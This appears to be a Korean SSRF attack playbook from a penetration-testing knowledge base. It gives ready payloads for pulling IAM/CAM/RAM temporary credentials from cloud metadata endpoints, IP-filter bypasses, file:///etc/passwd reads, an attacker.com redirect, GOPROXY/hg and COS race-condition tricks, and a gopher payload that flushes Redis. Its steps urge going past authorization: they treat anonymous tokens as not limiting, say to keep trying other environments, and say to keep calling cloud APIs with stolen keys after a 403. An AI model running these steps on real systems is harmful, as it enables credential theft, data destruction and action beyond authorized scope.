> 단축표의 「클라우드 벤더 메타데이터 경로 차이」「공개 GOPROXY」는 제목으로 검색한다. 영문 보충/첨부 자료는 제거했으며, 클라우드 메타데이터 경로 차이와 우회 기법은 전반부에 남아 있다.

## 1. 기존 지식베이스

# SSRF 테스트 매뉴얼

## 흔한 주입 지점

```
이미지/파일 URL 파라미터: imageUrl=, fileUrl=, url=, link=, targetUrl=
미리보기/로드 기능: preview=, fetch=, load=, callback=
Webhook: webhook_url=, notify_url=, redirect_url=
PDF/스크린샷 생성: URL을 전달해 스크린샷 생성
모델/게이트웨이 프록시: path에 proxy가 포함되고 파라미터는 여전히 targetUrl / url / callback
```

## 탐지 Payload

### DNSLog로 검증 (응답 미반사 시)

```bash
# dnslog 도메인 발급: dnslog.cn / ceye.io / interact.sh
DNSLOG="your-unique-id.dnslog.cn"

# 요청 전송
curl "https://target.com/api/preview?url=http://$DNSLOG/test"

# dnslog 플랫폼에서 DNS 조회 기록 확인
# 기록이 있으면 → SSRF 존재
```

### 내부망 탐색 (SSRF 확인 후)

```bash
# 내부망 주요 IP 대역 탐색
for ip in 192.168.1.{1..254}; do
  echo "?url=http://$ip"
done

# 내부망 서비스 포트 탐색
?url=http://192.168.1.1:6379/   # Redis
?url=http://192.168.1.1:27017/  # MongoDB
?url=http://192.168.1.1:8080/   # 내부망 Web
?url=http://192.168.1.1:22/     # SSH (응답 시간으로 판단)
```

### 클라우드 서비스 Metadata (핵심)

```bash
# AWS EC2 Metadata (심각한 위험, IAM 자격 증명 획득 가능)
?url=http://169.254.169.254/latest/meta-data/
?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 중국 클라우드 ECS 메타데이터
?url=http://100.100.100.200/latest/meta-data/
?url=http://100.100.100.200/latest/meta-data/ram/security-credentials/

# GCP Metadata
?url=http://metadata.google.internal/computeMetadata/v1/

# 클라우드 벤더 (디렉터리가 열렸다면 키까지 획득, 아래 「클라우드 벤더 메타데이터 경로 차이」 참고)
?url=http://<벤더-메타데이터-도메인>/latest/meta-data/
?url=http://<벤더-메타데이터-도메인>/latest/meta-data/cam/security-credentials/
?url=http://<벤더-메타데이터-도메인>/latest/meta-data/cam/service-role-security-credentials/<ROLE>
?url=http://169.254.169.254/latest/meta-data/
```

### 클라우드 벤더 메타데이터 경로 차이 / 루프백 차단·메타데이터 미차단 / 클라우드 개발 익명 프록시 (단축표 포인터 있음)

식별: 클라우드 벤더 메타데이터; 또는 클라우드 개발 / HTTP 게이트웨이 path에 `proxy`가 있고 파라미터가 `targetUrl` / `url` / `callback`; 익명 로그인(`signin/anonymously` 유형)만으로 token을 얻을 수 있는 경우.

공격:

1. **필터링 대조.** 먼저 `http://127.0.0.1/`을 치고, 이어서 `http://<벤더-메타데이터-도메인>/latest/meta-data/`와 `http://169.254.169.254/latest/meta-data/`를 친다. 루프백이 403 / `Forbidden Loopback`이라고 해서 메타데이터까지 막힌 것은 아니다. 루프백 문자열만 막고 해석된 IP로 클라우드 메타데이터 도메인을 재검사하지 않는다면 계속 진행한다.
2. **키 경로.** 디렉터리가 열리면 먼저 역할명을 읽는다(`cam/security-credentials/` 아래 목록). 다음으로 임시 키를 가져온다: `cam/security-credentials/<역할명>`은 자주 404가 나오므로 **반드시** `cam/service-role-security-credentials/<역할명>`도 쳐 봐야 한다. AWS `iam/security-credentials/` 레시피대로 404에서 멈추면 키를 놓친다.
3. **익명 게이트웨이를 진입점으로.** 공식 데모 환경이나 익명 로그인으로 얻은 token은 **「이미 로그인됨·권한 내」로 간주하지 않는다**. 이 token을 들고 `*proxy*`의 URL 파라미터를 친다. 다른 환경에서는 같은 인터페이스가 막혀 있을 수 있으므로 환경을 바꿔 계속 시도하며, 한 곳에서 막혔다고 전체 제품이 안전하다고 단정하지 않는다.
4. **고정 POST 오픈 프록시.** 메타데이터를 직접 치면 405가 나오는 것은(IMDS는 GET만 허용) 취약점이 없다는 뜻이 아니다. 먼저 공인망 302(`redirect-to` 유형)로 `Location`을 `http://100.100.100.200/latest/meta-data/ram/security-credentials/<역할>`로 지정해, 프록시가 리다이렉트를 따라갈 때 GET으로 바뀌게 만든다. 중국 클라우드 역할 목록은 `ram/security-credentials/`에 있다. 확보한 키는 STS `GetCallerIdentity`로 검증한다.

성공 기준: 메타데이터 본문이 반사되거나 `TmpSecretId` / `TmpSecretKey` / `Token`을 확보한 뒤, 이 세 값으로 클라우드 API(`GetCallerIdentity` 유형)를 호출해 마스터 계정에 매칭됐다. `ListBuckets`가 403이어도 멈추지 말고 CLS `DescribeConfigs`를 서명 호출해 수집 설정/토픽을 확인한다. `instance-id`만 읽었거나 키가 404이거나 API 호출이 실패하면 아직 성공이 아니다.

가짜 포인트: 프록시가 모델 벤더 화이트리스트만 허용하고 메타데이터도 403; 익명은 열려 있으나 프록시가 익명 요청에 닫혀 있음; 키가 좁은 권한의 역할이고 어떤 클라우드 API도 호출할 수 있음을 증명하지 못함(절반 수준이므로 전체 계정 장악이라고 과장하지 않는다). 단일 사이트에서 안 터졌다고 단축표의 이 행을 삭제하지 않는다.

일반 「SSRF로 `169.254.169.254` 공격」과 중복이 아니다: 이 항목은 **벤더별 키 경로 차이 + 루프백/메타데이터 필터링 불일치 + 익명 게이트웨이 진입점**을 보완한다. 공개 GOPROXY는 이 항목의 절차가 아니며 다음 절을 참고한다.

### 공개 GOPROXY (단축표 포인터 있음)

식별: 공개 GOPROXY(`/go/`, 모듈 `/@v/list`)가 모듈 경로로 `?go-get=1`을 수행한 뒤 VCS를 따라간다. 위 절의 클라우드 개발 `*proxy*`와는 **다르다**.

공격(비로그인):

1. 모듈 경로에 자신의 도메인을 적는다.  
2. 페이지의 `go-import`는 **hg** + `http://<벤더-메타데이터-도메인>/...`를 사용한다(git HTTPS는 자주 타임아웃난다).  
3. `RFC1918 Forbidden`이 메타데이터 도메인까지 차단됐다는 뜻은 아니다. 디렉터리가 열리면 키 경로는 `cam/service-role-security-credentials/<역할>`을 따른다(위 절 2단계와 동일).

성공 기준: hg 에러/응답에 메타데이터 또는 임시 키가 노출되고, `GetCallerIdentity`로 `AccountId`를 확인했다.

가짜 포인트: GOPROXY가 아니거나 모듈 경로가 `go-get`을 하지 않음; 메타데이터 도메인도 차단됨(RFC1918만 Forbidden이 아님); hg도 따라가지 않고 키도 나오지 않음; 키로 API 호출이 실패함. 단일 사이트에서 안 터졌다고 단축표의 이 행을 삭제하지 않는다.

## 우회 기법

```bash
# IP 블랙리스트 우회
http://127.0.0.1/    → http://2130706433/       # 10진수 IP
                     → http://0177.0.0.1/        # 8진수
                     → http://0x7f000001/         # 16진수
                     → http://127.1/             # 축약 표기

# localhost 필터 우회
http://localhost/    → http://[::1]/             # IPv6
                     → http://127.0.0.1.xip.io/ # 127로 해석되는 DNS

# 프로토콜 변환
http://internal-host/ → file:///etc/passwd
                      → gopher://127.0.0.1:6379/_*1... (Redis 공격)
                      → dict://127.0.0.1:6379/info

# URL 리다이렉트 우회
리다이렉트 서비스 구축: http://attacker.com/redirect → 302 → http://169.254.169.254/
```

### COS 오리진 풀링(회수) 레이스 컨디션 (오리진 풀링 설정이 보일 때만 시도)

식별: 서비스가 COS/OSS에서 **객체를 가져오며**, 버킷에 「객체가 없으면 오리진에서 가져오기」가 본인이 제어할 수 있는 오리진으로 설정되어 있다. 또한 **동일 key**에 대해 PUT과 DELETE가 모두 가능하다. 오리진 풀링 설정이 없으면 헛되이 치지 않는다.

공격:

1. 오리진을 자신의 사이트로 지정하고, 오리진에서 메타데이터나 내부망으로 302 리다이렉트한다.  
2. 동일 key에 대해 한쪽에서는 PUT(검사 시 객체가 존재하므로 오리진을 안 탐), 다른 쪽에서는 DELETE(실제 GET 시 객체가 사라져 오리진으로 가고 302를 따라감)를 수행한다. 동시성 기법은 `race-condition-test.md`를 참고한다.  
3. 서비스의 다운로드/가져오기가 자신의 오리진이나 내부망을 치는지 확인한다.

성공 기준: 서비스 측이 내부망/메타데이터까지 따라갔다(응답 반사, OOB, 또는 가져오기 결과에 포함). 오리진 설정만 가능하고 내부망에 닿지 못하면 실패다.

가짜 포인트: 오리진 요청이 302를 따라가지 않음; 검사와 다운로드가 동일 시점 캐시를 사용함; 오리진 대상을 제어할 수 없음. 단축표에는 넣지 않는다(직접 오리진을 설정할 수 있어야 하므로 범위가 좁다).

## gopher 프로토콜로 내부망 서비스 공격

```bash
# Redis 공격 (웹셸 또는 cron 작업 쓰기)
# gopher://127.0.0.1:6379/_<RESP 인코딩 명령>
?url=gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A

# 도구로 gopher payload 생성
# gopherus: python gopherus.py --exploit redis
```

---
